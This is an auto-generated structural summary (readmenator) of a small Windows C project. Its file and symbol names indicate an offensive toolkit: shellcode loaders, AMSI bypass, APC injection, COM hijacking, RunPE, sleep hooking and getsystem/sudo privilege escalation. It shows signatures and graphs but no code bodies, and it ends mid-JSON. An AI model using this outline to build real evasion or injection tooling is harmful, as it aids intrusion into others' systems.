# Polyglot Codebase Knowledge Graph

> Generated offline by **readmenator**. 8 files, 219 symbols, 18 imports. Supports C, C++, Python, Go, Rust, JS/TS, Java, C#, Shell, PHP, Dart, GDScript, Nim, ASM, Ruby, Swift, Kotlin, Scala, Lua, Elixir.
> No LLMs. No tokens. Pure static analysis. See more [here](https://github.com/grisuno/ReadMenator)

**Start here:** Statistics Dashboard for scope, God Nodes for blast radius, Architecture Reference for per-file API. Agents: prefer `readmenator-agent/INDEX.md` + `SYMBOLS.md`.

**Wiki:** prefer `readmenator-wiki/index.md` for progressive disclosure: one synthesis page per community, `connections.json` with EXTRACTED vs INFERRED confidence, `queries.md` log, `REPORT.md` audit.

**Confidence:** EXTRACTED = parsed from source, INFERRED = heuristic bridge, AMBIGUOUS = reported, never hidden. See `readmenator-wiki/REPORT.md`.

**Total Files Parsed:** 8 | **Total Symbols Extracted:** 219 | **Total Imports:** 18
 | **Resolved Imports:** 5

<!-- ranking_model: v1.0 | weights: {ppr:0.45,auth:0.2,test:0.15,doc:0.1,fresh:0.1} | alpha:0.85 | commit:1e0fd0b | date:2026-07-18 -->


## Table of Contents

1. [Statistics Dashboard](#statistics-dashboard)
2. [Architectural Layers](#architectural-layers)
3. [Ranked Context](#ranked-context)
4. [God Nodes](#god-nodes)
5. [Community Analysis](#community-analysis)
6. [Suggested Questions](#suggested-questions)
7. [Hotspot Analysis](#hotspot-analysis)
8. [Change Impact Analysis](#change-impact-analysis)
9. [Suggested Linting Rules](#suggested-linting-rules)
10. [Dataflow Analysis](#dataflow-analysis)
11. [Concept Graph](#concept-graph)
12. [Orphans](#orphans)
13. [Query Recipes](#query-recipes)
14. [Structural Knowledge Map](#structural-knowledge-map)
15. [UML Class Diagram](#uml-class-diagram)
16. [Code Property Graph](#code-property-graph)
17. [Architecture Reference](#architecture-reference)
    - [C (6 files)](#c-6-files)
    - [H (1 files)](#h-1-files)
    - [SH (1 files)](#sh-1-files)

---

## Statistics Dashboard

| Metric | Value |
|--------|-------|
| Total Files | 8 |
| Total Symbols | 219 |
| Total Imports | 18 |
| Call Edges | 0 |
| Inheritance Edges | 0 |
| Languages | 3 |
| Avg Symbols/File | 27.4 |
| Avg Imports/File | 2.2 |
| Resolved Imports | 5 |

### Top Files by Import Count (Fan-Out)

| File | Imports | Symbols | Language |
|------|---------|---------|----------|
| `loader2.c` | 7 | 17 | c |
| `getsystem.c` | 2 | 9 | c |
| `loader.c` | 2 | 52 | c |
| `loader_fluc.c` | 2 | 78 | c |
| `shellcodeloader.c` | 2 | 38 | c |
| `sudo.c` | 2 | 21 | c |
| `beacon.h` | 1 | 4 | h |

### Top Files by Imported-By Count (Fan-In)

| File | Imported By | Symbols | Language |
|------|-------------|---------|----------|
| `beacon.h` | 5 | 4 | h |

---

## Architectural Layers

Auto-detected from path patterns, naming conventions, and imported frameworks.

| Layer | Files |
|-------|-------|
| utility | 8 |

### utility

- `beacon.h` (h, 4 symbols)
- `build.sh` (sh, 0 symbols)
- `getsystem.c` (c, 9 symbols)
- `loader.c` (c, 52 symbols)
- `loader2.c` (c, 17 symbols)
- `loader_fluc.c` (c, 78 symbols)
- `shellcodeloader.c` (c, 38 symbols)
- `sudo.c` (c, 21 symbols)

---

## Ranked Context

Files ranked by composite score for the current query context. The ranking combines Personalized PageRank (query relevance), global authority, test coverage, documentation coverage, and code freshness. Model: v1.0.

| Rank | File | Composite | PPR | Authority | Test | Doc |
|------|------|-----------|-----|-----------|------|-----|
| 1 | `beacon.h` | 0.3329 | 0.5122 | 0.5122 | 0.00 | 0.00 |
| 2 | `shellcodeloader.c` | 0.0924 | 0.0976 | 0.0976 | 0.00 | 0.29 |
| 3 | `getsystem.c` | 0.0856 | 0.0976 | 0.0976 | 0.00 | 0.22 |
| 4 | `loader.c` | 0.0826 | 0.0976 | 0.0976 | 0.00 | 0.19 |
| 5 | `sudo.c` | 0.0825 | 0.0976 | 0.0976 | 0.00 | 0.19 |
| 6 | `loader_fluc.c` | 0.0788 | 0.0976 | 0.0976 | 0.00 | 0.15 |
| 7 | `loader2.c` | 0.0412 | 0.0000 | 0.0000 | 0.00 | 0.41 |
| 8 | `build.sh` | 0.0000 | 0.0000 | 0.0000 | 0.00 | 0.00 |

---

## God Nodes

Most architecturally central files ranked by combined import/export degree and symbol richness.

| File | Score | Connections | PageRank |
|------|-------|-------------|----------|
| `beacon.h` | 10.4 | | 0.5122 |
| `loader_fluc.c` | 9.8 | | 0.0976 |
| `loader.c` | 7.2 | | 0.0976 |
| `shellcodeloader.c` | 5.8 | | 0.0976 |
| `sudo.c` | 4.1 | | 0.0976 |
| `getsystem.c` | 2.9 | | 0.0976 |
| `loader2.c` | 1.7 | | 0.0000 |
| `build.sh` | 0.0 | | 0.0000 |

---

## Community Analysis

Files grouped by import-based community detection. Cohesion measures how tightly connected each community is internally.

### root (Cohesion: 1.00)

**6 files** in this community:

- `beacon.h` (h, 4 symbols)
- `getsystem.c` (c, 9 symbols)
- `loader.c` (c, 52 symbols)
- `loader_fluc.c` (c, 78 symbols)
- `shellcodeloader.c` (c, 38 symbols)
- `sudo.c` (c, 21 symbols)

---

## Suggested Questions

Auto-generated exploration prompts based on graph structure:

- What does beacon.h depend on, and what depends on it? (5 connections)
- What does loader_fluc.c depend on, and what depends on it? (1 connections)
- What does loader.c depend on, and what depends on it? (1 connections)
- How are the 6 files in 'root' related to each other?
- What is datap in beacon.h and how is it used?

---

## Hotspot Analysis

Files ranked by combined complexity (symbol count) and centrality (connection count). High-scoring files are architecturally critical and may need refactoring attention.

| File | Complexity | Centrality | Combined | Symbols | Connections |
|------|-----------|------------|----------|---------|-------------|
| `beacon.h` | 0.051 | 1.000 | 0.621 | 4 | 11 |
| `shellcodeloader.c` | 0.487 | 0.273 | 0.358 | 38 | 3 |
| `getsystem.c` | 0.115 | 0.273 | 0.210 | 9 | 3 |
| `loader.c` | 0.667 | 0.273 | 0.430 | 52 | 3 |
| `sudo.c` | 0.269 | 0.273 | 0.271 | 21 | 3 |
| `loader_fluc.c` | 1.000 | 0.273 | 0.564 | 78 | 3 |
| `loader2.c` | 0.218 | 0.636 | 0.469 | 17 | 7 |
| `build.sh` | 0.000 | 0.000 | 0.000 | 0 | 0 |

---

## Dataflow Analysis

Procedural intra-function dataflow findings (zero tokens, regex-based heuristics, all INFERRED). Each lead is grounded at file:line for manual review.

**1 findings** (UNCHECKED_ALLOC: 1).

| File | Function | Line | Kind | Variable | Description |
|------|----------|------|------|----------|-------------|
| `loader2.c` | `EnhancedMemoryFluctuationWithAdvancedVEH` | 435 | `UNCHECKED_ALLOC` | `xor_key` | Result of allocator stored in `xor_key` is never checked against NULL. |

---

## Concept Graph

Semantic second-brain layer: nouns are concept nodes, verbs are edges. Each noun maps atomically to a file set (EXTRACTED); each verb aggregates structural imports, calls, and inherits into consumes, invokes, extends, depends_on, or bridges (INFERRED).

**50 concepts, 98 relations.**

| Concept | Files | Mentions |
|---------|-------|----------|
| `imp` | 5 | 33 |
| `get` | 5 | 20 |
| `handle` | 5 | 9 |
| `address` | 5 | 7 |
| `load` | 5 | 7 |
| `proc` | 5 | 7 |
| `lean` | 5 | 6 |
| `library` | 5 | 6 |
| `mean` | 5 | 6 |
| `win32` | 5 | 6 |
| `define` | 4 | 6 |
| `stricmp` | 4 | 6 |
| `bypass` | 4 | 4 |
| `winhttp` | 3 | 21 |
| `data` | 3 | 10 |
| `proxy` | 3 | 9 |
| `loader` | 3 | 8 |
| `memory` | 3 | 8 |
| `default` | 3 | 6 |
| `process` | 3 | 6 |
| `ntstatus` | 3 | 5 |
| `success` | 3 | 5 |
| `tipos` | 3 | 5 |
| `args` | 3 | 4 |
| `close` | 3 | 4 |
| `hinternet` | 3 | 4 |
| `accept` | 3 | 3 |
| `access` | 3 | 3 |
| `additional` | 3 | 3 |
| `directos` | 3 | 3 |

### Verb Edges

| Source | Verb | Target | Strength | Evidence |
|--------|------|--------|----------|----------|
| `address` | `consumes` | `beacon` | 1.00 | 5 |
| `address` | `depends_on` | `beacon` | 1.00 | 5 |
| `get` | `consumes` | `beacon` | 1.00 | 5 |
| `get` | `depends_on` | `beacon` | 1.00 | 5 |
| `handle` | `consumes` | `beacon` | 1.00 | 5 |
| `handle` | `depends_on` | `beacon` | 1.00 | 5 |
| `imp` | `consumes` | `beacon` | 1.00 | 5 |
| `imp` | `depends_on` | `beacon` | 1.00 | 5 |
| `lean` | `consumes` | `beacon` | 1.00 | 5 |
| `lean` | `depends_on` | `beacon` | 1.00 | 5 |
| `library` | `consumes` | `beacon` | 1.00 | 5 |
| `library` | `depends_on` | `beacon` | 1.00 | 5 |
| `load` | `consumes` | `beacon` | 1.00 | 5 |
| `load` | `depends_on` | `beacon` | 1.00 | 5 |
| `mean` | `consumes` | `beacon` | 1.00 | 5 |
| `mean` | `depends_on` | `beacon` | 1.00 | 5 |
| `proc` | `consumes` | `beacon` | 1.00 | 5 |
| `proc` | `depends_on` | `beacon` | 1.00 | 5 |
| `win32` | `consumes` | `beacon` | 1.00 | 5 |
| `win32` | `depends_on` | `beacon` | 1.00 | 5 |
| `define` | `consumes` | `beacon` | 0.80 | 4 |
| `define` | `depends_on` | `beacon` | 0.80 | 4 |
| `stricmp` | `consumes` | `beacon` | 0.80 | 4 |
| `stricmp` | `depends_on` | `beacon` | 0.80 | 4 |
| `accept` | `consumes` | `beacon` | 0.60 | 3 |
| `accept` | `depends_on` | `beacon` | 0.60 | 3 |
| `access` | `consumes` | `beacon` | 0.60 | 3 |
| `access` | `depends_on` | `beacon` | 0.60 | 3 |
| `additional` | `consumes` | `beacon` | 0.60 | 3 |
| `additional` | `depends_on` | `beacon` | 0.60 | 3 |

### Dialectic Prompts

- Thesis: `accept` centralizes 3 files; Antithesis: `access` pulls 3 files with 3 shared (Jaccard 1.00); Synthesis: should they merge, split by layer, or keep `bridges` explicit?
- Thesis: `accept` centralizes 3 files; Antithesis: `additional` pulls 3 files with 3 shared (Jaccard 1.00); Synthesis: should they merge, split by layer, or keep `bridges` explicit?
- Thesis: `accept` centralizes 3 files; Antithesis: `address` pulls 5 files with 3 shared (Jaccard 0.60); Synthesis: should they merge, split by layer, or keep `bridges` explicit?
- Thesis: `accept` centralizes 3 files; Antithesis: `aes` pulls 2 files with 2 shared (Jaccard 0.67); Synthesis: should they merge, split by layer, or keep `bridges` explicit?
- Thesis: `accept` centralizes 3 files; Antithesis: `args` pulls 3 files with 3 shared (Jaccard 1.00); Synthesis: should they merge, split by layer, or keep `bridges` explicit?
- Thesis: `accept` centralizes 3 files; Antithesis: `bof` pulls 2 files with 2 shared (Jaccard 0.67); Synthesis: should they merge, split by layer, or keep `bridges` explicit?
- Thesis: `accept` centralizes 3 files; Antithesis: `bypass` pulls 4 files with 3 shared (Jaccard 0.75); Synthesis: should they merge, split by layer, or keep `bridges` explicit?
- Thesis: `accept` centralizes 3 files; Antithesis: `calg` pulls 2 files with 2 shared (Jaccard 0.67); Synthesis: should they merge, split by layer, or keep `bridges` explicit?
- Thesis: `accept` centralizes 3 files; Antithesis: `current` pulls 2 files with 2 shared (Jaccard 0.67); Synthesis: should they merge, split by layer, or keep `bridges` explicit?
- Thesis: `accept` centralizes 3 files; Antithesis: `data` pulls 3 files with 3 shared (Jaccard 1.00); Synthesis: should they merge, split by layer, or keep `bridges` explicit?

---

## Change Impact Analysis

Files sorted by how many other files would be affected if they changed. High-impact files should be changed with caution.

| File | Direct Dependents | Transitive Dependents | Total Impact |
|------|------------------|----------------------|--------------|
| `beacon.h` | 5 | 0 | 5 |
| `build.sh` | 0 | 0 | 0 |
| `getsystem.c` | 0 | 0 | 0 |
| `loader.c` | 0 | 0 | 0 |
| `loader2.c` | 0 | 0 | 0 |
| `loader_fluc.c` | 0 | 0 | 0 |
| `shellcodeloader.c` | 0 | 0 | 0 |
| `sudo.c` | 0 | 0 | 0 |

---

## Suggested Linting Rules

Automatically suggested linting and security rules based on patterns detected in the codebase. These can be exported as Semgrep rules using the `--export-rules` flag.

| Rule ID | Severity | Description | Language | Matches |
|---------|----------|-------------|----------|---------|
| `RM001` | info | Large number of functions in c: 63 total | c | 63 |

---

## Orphans

Files with no documentation or low connectivity. These are candidates for documentation investment or cleanup.

- `beacon.h` (4 symbols, no doc)
- `build.sh` (0 symbols, no doc)

---

## Query Recipes

Example queries you can run against this knowledge base using the ranking engine:

```
# Find files most relevant to a concept
readmenator query "Where is the import resolver implemented?"

# Rank files by relevance to a topic
readmenator query "How does documentation generation work?"

# Explain why a file ranks highly
readmenator query "explain readmenator/_documentation.py"

# Trace dependency paths with ranked context
readmenator query "path from CLI to exporter"
```

The ranking model uses the following signals:

- **Personalized PageRank** (45% weight): query-specific relevance via seed propagation
- **Global Authority** (20% weight): structural importance via standard PageRank
- **Test Coverage** (15% weight): fraction of symbols referenced in test files
- **Doc Coverage** (10% weight): presence of docstrings and file-level docs
- **Freshness** (10% weight): recent modification activity

Results include score decomposition and justification paths for each ranked item.

---

## Structural Knowledge Map

```mermaid
graph TD
    classDef mod fill:#1e1e1e,stroke:#ff6666,stroke-width:2px,color:#fff;
    classDef cls fill:#2d2d2d,stroke:#4ec9b0,stroke-width:2px,color:#fff;
    classDef fn fill:#333,stroke:#dcdcaa,stroke-width:1px,color:#dcdcaa;
    classDef ext fill:#111,stroke:#666,stroke-dasharray:5 5,color:#aaa;
    loader2_c["loader2.c (c)"]
    class loader2_c mod;
    loader2_c_IsMemoryReadableSafe["IsMemoryReadableSafe"]
    class loader2_c_IsMemoryReadableSafe fn;
    loader2_c --> loader2_c_IsMemoryReadableSafe
    loader2_c_CorrectedAPCBasedInjection["CorrectedAPCBasedInjection"]
    class loader2_c_CorrectedAPCBasedInjection fn;
    loader2_c --> loader2_c_CorrectedAPCBasedInjection
    loader2_c_FunctionalCOMHijack["FunctionalCOMHijack"]
    class loader2_c_FunctionalCOMHijack fn;
    loader2_c --> loader2_c_FunctionalCOMHijack
    loader2_c_EnhancedVectoredExceptionHandler["EnhancedVectoredExceptionHandler"]
    class loader2_c_EnhancedVectoredExceptionHandler fn;
    loader2_c --> loader2_c_EnhancedVectoredExceptionHandler
    loader2_c_EnhancedAMSIBypass["EnhancedAMSIBypass"]
    class loader2_c_EnhancedAMSIBypass fn;
    loader2_c --> loader2_c_EnhancedAMSIBypass
    subgraph community_0 ["root"]
    loader_fluc_c["loader_fluc.c (c)"]
    class loader_fluc_c mod;
    loader_c["loader.c (c)"]
    class loader_c mod;
    shellcodeloader_c["shellcodeloader.c (c)"]
    class shellcodeloader_c mod;
    sudo_c["sudo.c (c)"]
    class sudo_c mod;
    getsystem_c["getsystem.c (c)"]
    class getsystem_c mod;
    beacon_h["beacon.h (h)"]
    class beacon_h mod;
    build_sh["build.sh (sh)"]
    class build_sh mod;
    end
    getsystem_c -- resolved_imports --> beacon_h
    loader_c -- resolved_imports --> beacon_h
    loader_fluc_c -- resolved_imports --> beacon_h
    shellcodeloader_c -- resolved_imports --> beacon_h
    sudo_c -- resolved_imports --> beacon_h
    ext_windows_h["windows.h"]
    class ext_windows_h ext;
    beacon_h -.->|imports| ext_windows_h
    getsystem_c -.->|imports| ext_windows_h
    ext_beacon_h["beacon.h"]
    class ext_beacon_h ext;
    getsystem_c -.->|imports| ext_beacon_h
    loader_c -.->|imports| ext_windows_h
    loader_c -.->|imports| ext_beacon_h
    loader2_c -.->|imports| ext_windows_h
    ext_wininet_h["wininet.h"]
    class ext_wininet_h ext;
    loader2_c -.->|imports| ext_wininet_h
    ext_stdio_h["stdio.h"]
    class ext_stdio_h ext;
    loader2_c -.->|imports| ext_stdio_h
    ext_stdlib_h["stdlib.h"]
    class ext_stdlib_h ext;
    loader2_c -.->|imports| ext_stdlib_h
    ext_string_h["string.h"]
    class ext_string_h ext;
    loader2_c -.->|imports| ext_string_h
    ext_process_h["process.h"]
    class ext_process_h ext;
    loader2_c -.->|imports| ext_process_h
    ext_tlhelp32_h["tlhelp32.h"]
    class ext_tlhelp32_h ext;
    loader2_c -.->|imports| ext_tlhelp32_h
    loader_fluc_c -.->|imports| ext_windows_h
    loader_fluc_c -.->|imports| ext_beacon_h
    shellcodeloader_c -.->|imports| ext_windows_h
    shellcodeloader_c -.->|imports| ext_beacon_h
    sudo_c -.->|imports| ext_windows_h
    sudo_c -.->|imports| ext_beacon_h
```

---

## UML Class Diagram

Auto-generated Mermaid class diagram from parsed class-level symbols. Shows classes, structs, interfaces, traits, and their methods with inheritance and dependency relationships.

```mermaid
classDiagram
  class beacon_h_datap {
    <<struct>>
  }
  class getsystem_c_tagPROCESSENTRY32 {
    <<struct>>
    +my_stricmp(const char* s1, const char* s2)
    +go(char *args, int alen)
  }
  class loader_c__BASE_RELOCATION_ENTRY {
    <<struct>>
    +my_stricmp(const char *s1, const char *s2)
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strcpy(char* dst, const char* src)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      char* host, int* port, ch...
    +hookGetCommandLineW()
    +hookGetCommandLineA()
    +hook__p___argv(void)
    +hook__p___wargv(void)
    +hook__p___argc(void)
  }
  class loader_c__MODULEINFO {
    <<struct>>
    +my_stricmp(const char *s1, const char *s2)
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strcpy(char* dst, const char* src)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      char* host, int* port, ch...
    +hookGetCommandLineW()
    +hookGetCommandLineA()
    +hook__p___argv(void)
    +hook__p___wargv(void)
    +hook__p___argc(void)
  }
  class loader_c_DATA {
    <<struct>>
    +my_stricmp(const char *s1, const char *s2)
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strcpy(char* dst, const char* src)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      char* host, int* port, ch...
    +hookGetCommandLineW()
    +hookGetCommandLineA()
    +hook__p___argv(void)
    +hook__p___wargv(void)
    +hook__p___argc(void)
  }
  class loader_fluc_c__MODULEINFO {
    <<struct>>
    +my_memcpy(void* d, const void* s, SIZE_T n)
    +my_stricmp(const char* a, const char* b)
    +VEH(PEXCEPTION_POINTERS p)
    +InstallHook(BYTE* target, LPVOID hook, BYTE* backup)
    +RemoveHook(BYTE* target, BYTE* backup)
    +HookedSleep(DWORD ms)
    +GetNTHeaders(char* pe_buffer)
    +GetPEDirectory(PVOID pe_buffer, size_t dir_id)
    +RepairIAT(PVOID modulePtr)
    +RunPE(LPVOID lpParameter)
  }
  class loader_fluc_c_DATA {
    <<struct>>
    +my_memcpy(void* d, const void* s, SIZE_T n)
    +my_stricmp(const char* a, const char* b)
    +VEH(PEXCEPTION_POINTERS p)
    +InstallHook(BYTE* target, LPVOID hook, BYTE* backup)
    +RemoveHook(BYTE* target, BYTE* backup)
    +HookedSleep(DWORD ms)
    +GetNTHeaders(char* pe_buffer)
    +GetPEDirectory(PVOID pe_buffer, size_t dir_id)
    +RepairIAT(PVOID modulePtr)
    +RunPE(LPVOID lpParameter)
  }
  class loader_fluc_c_SLEEP_HOOK {
    <<struct>>
    +my_memcpy(void* d, const void* s, SIZE_T n)
    +my_stricmp(const char* a, const char* b)
    +VEH(PEXCEPTION_POINTERS p)
    +InstallHook(BYTE* target, LPVOID hook, BYTE* backup)
    +RemoveHook(BYTE* target, BYTE* backup)
    +HookedSleep(DWORD ms)
    +GetNTHeaders(char* pe_buffer)
    +GetPEDirectory(PVOID pe_buffer, size_t dir_id)
    +RepairIAT(PVOID modulePtr)
    +RunPE(LPVOID lpParameter)
  }
  class loader_fluc_c_FLUX_CTX {
    <<struct>>
    +my_memcpy(void* d, const void* s, SIZE_T n)
    +my_stricmp(const char* a, const char* b)
    +VEH(PEXCEPTION_POINTERS p)
    +InstallHook(BYTE* target, LPVOID hook, BYTE* backup)
    +RemoveHook(BYTE* target, BYTE* backup)
    +HookedSleep(DWORD ms)
    +GetNTHeaders(char* pe_buffer)
    +GetPEDirectory(PVOID pe_buffer, size_t dir_id)
    +RepairIAT(PVOID modulePtr)
    +RunPE(LPVOID lpParameter)
  }
  class shellcodeloader_c__CLIENT_ID {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)
  }
  class shellcodeloader_c__UNICODE_STRING {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)
  }
  class shellcodeloader_c__OBJECT_ATTRIBUTES {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)
  }
  class shellcodeloader_c__PEB_LDR_DATA {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)
  }
  class shellcodeloader_c__LDR_MODULE {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)
  }
  class shellcodeloader_c__PEB {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)
  }
  class shellcodeloader_c_DATA {
    <<struct>>
    +my_memcpy(void* dst, const void* src, size_t len)
    +my_strlen(const char* str)
    +my_atoi(const char* str)
    +ParseArgs(const char* args, int alen,
                      DWORD* pid, char* dll, ch...
    +HashStringFowlerNollVoVariant1aA(LPCSTR String)
    +HashStringFowlerNollVoVariant1aW(LPCWSTR String)
    +_GetModuleHandle(ULONG dllHash)
    +_GetProcAddress(HMODULE dllBase, ULONG funcHash)
    +GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtua...
    +findMemoryHole(HANDLE proc, UINT_PTR exportAddr, SIZE_T size)
  }
  class sudo_c_tagPROCESSENTRY32 {
    <<struct>>
    +my_stricmp(const char* s1, const char* s2)
    +go(char *args, int alen)
    +my_stricmp(const char* s1, const char* s2)
    +go(char *args, int alen)
  }
  class sudo_c_tagPROCESSENTRY32 {
    <<struct>>
    +my_stricmp(const char* s1, const char* s2)
    +go(char *args, int alen)
    +my_stricmp(const char* s1, const char* s2)
    +go(char *args, int alen)
  }
  getsystem_c_tagPROCESSENTRY32 --> beacon_h_datap : uses
  loader_c_DATA --> beacon_h_datap : uses
  loader_c__BASE_RELOCATION_ENTRY --> beacon_h_datap : uses
  loader_c__MODULEINFO --> beacon_h_datap : uses
  loader_fluc_c_DATA --> beacon_h_datap : uses
  loader_fluc_c_FLUX_CTX --> beacon_h_datap : uses
  loader_fluc_c_SLEEP_HOOK --> beacon_h_datap : uses
  loader_fluc_c__MODULEINFO --> beacon_h_datap : uses
  shellcodeloader_c_DATA --> beacon_h_datap : uses
  shellcodeloader_c__CLIENT_ID --> beacon_h_datap : uses
  shellcodeloader_c__LDR_MODULE --> beacon_h_datap : uses
  shellcodeloader_c__OBJECT_ATTRIBUTES --> beacon_h_datap : uses
  shellcodeloader_c__PEB --> beacon_h_datap : uses
  shellcodeloader_c__PEB_LDR_DATA --> beacon_h_datap : uses
  shellcodeloader_c__UNICODE_STRING --> beacon_h_datap : uses
  sudo_c_tagPROCESSENTRY32 --> beacon_h_datap : uses
```

---

## Code Property Graph

Machine-readable Code Property Graph (CPG) in JSON-LD format. This block allows AI agents to parse the full structural graph without additional file reads. Compatible with GraphRAG pipelines.

```json
{"@context": "https://schema.org", "analysis": {"communities": [{"cohesion": 1.0, "id": 0, "label": "root", "size": 6}], "god_nodes": [{"node_id": "beacon.h", "score": 10.4}, {"node_id": "loader_fluc.c", "score": 9.8}, {"node_id": "loader.c", "score": 7.2}, {"node_id": "shellcodeloader.c", "score": 5.8}, {"node_id": "sudo.c", "score": 4.1}, {"node_id": "getsystem.c", "score": 2.9}, {"node_id": "loader2.c", "score": 1.7}, {"node_id": "build.sh", "score": 0.0}], "surprising_connections": []}, "edges": [{"confidence": "EXTRACTED", "relation": "imports", "source": "beacon.h", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "getsystem.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "getsystem.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "wininet.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "stdio.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "stdlib.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "string.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "process.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader2.c", "target": "tlhelp32.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader_fluc.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "loader_fluc.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "shellcodeloader.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "shellcodeloader.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "sudo.c", "target": "windows.h"}, {"confidence": "EXTRACTED", "relation": "imports", "source": "sudo.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "getsystem.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "loader.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "loader_fluc.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "shellcodeloader.c", "target": "beacon.h"}, {"confidence": "EXTRACTED", "relation": "resolved_imports", "source": "sudo.c", "target": "beacon.h"}], "generator": "readmenator", "metadata": {"edge_count": 23, "file_count": 8, "language_count": 3, "symbol_count": 219}, "nodes": [{"id": "beacon.h", "kind": "module", "label": "beacon.h", "language": "h", "sha256": "eafbe98058a9ecf5", "symbol_count": 4, "symbols": [{"kind": "struct", "line": 6, "name": "datap"}, {"kind": "macro", "line": 2, "name": "BEACON_H", "signature": "#define BEACON_H"}, {"kind": "macro", "line": 22, "name": "CALLBACK_OUTPUT", "signature": "#define CALLBACK_OUTPUT"}, {"kind": "macro", "line": 23, "name": "CALLBACK_ERROR", "signature": "#define CALLBACK_ERROR"}]}, {"id": "build.sh", "kind": "module", "label": "build.sh", "language": "sh", "sha256": "47b6c85d9381e8f2", "symbol_count": 0, "symbols": []}, {"id": "getsystem.c", "kind": "module", "label": "getsystem.c", "language": "c", "sha256": "7da750a6a8a4023e", "symbol_count": 9, "symbols": [{"kind": "struct", "line": 